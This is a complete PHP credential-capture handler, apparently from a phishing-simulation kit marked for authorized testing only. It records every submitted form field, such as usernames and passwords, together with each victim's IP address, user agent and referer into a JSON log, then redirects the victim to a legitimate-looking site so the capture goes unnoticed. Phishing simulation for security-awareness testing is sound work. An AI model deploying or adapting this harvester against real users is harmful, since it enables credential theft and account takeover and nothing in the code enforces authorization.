<?php
// Credential capture handler for phishing simulation — AUTHORIZED TESTING ONLY.
// Hardened: POST-only, atomic locked writes, open-redirect / header-injection safe.

if (($_SERVER['REQUEST_METHOD'] ?? 'GET') !== 'POST') {
    http_response_code(405);
    exit();
}

$data = [
    'timestamp'    => date('Y-m-d H:i:s'),
    'ip'           => $_SERVER['REMOTE_ADDR'] ?? '',
    'forwardedFor' => $_SERVER['HTTP_X_FORWARDED_FOR'] ?? '',
    'user_agent'   => $_SERVER['HTTP_USER_AGENT'] ?? '',
    'source'       => $_SERVER['HTTP_REFERER'] ?? 'unknown',
    'fields'       => $_POST,
];

// Atomic read-modify-write under an exclusive lock (prevents concurrent-write loss).
require_once __DIR__ . '/capture_path.php';
$logFile = pretext_data_dir() . '/captured.json';
$fp = fopen($logFile, 'c+');
if ($fp !== false) {
    flock($fp, LOCK_EX);
    $raw      = stream_get_contents($fp);
    $existing = $raw ? json_decode($raw, true) : [];
    if (!is_array($existing)) $existing = [];
    $existing[] = $data;
    rewind($fp);
    ftruncate($fp, 0);
    fwrite($fp, json_encode($existing, JSON_PRETTY_PRINT));
    fflush($fp);
    flock($fp, LOCK_UN);
    fclose($fp);
}

// Redirect to a legitimate site. Validate to block open-redirect abuse and
// strip CR/LF so the value can never inject extra response headers.
$redirect = $_POST['_redirect'] ?? 'https://www.google.com';
$redirect = str_replace(["\r", "\n"], '', $redirect);
if (!preg_match('#^https?://#i', $redirect) || !filter_var($redirect, FILTER_VALIDATE_URL)) {
    $redirect = 'https://www.google.com';
}
header('Location: ' . $redirect);
exit();
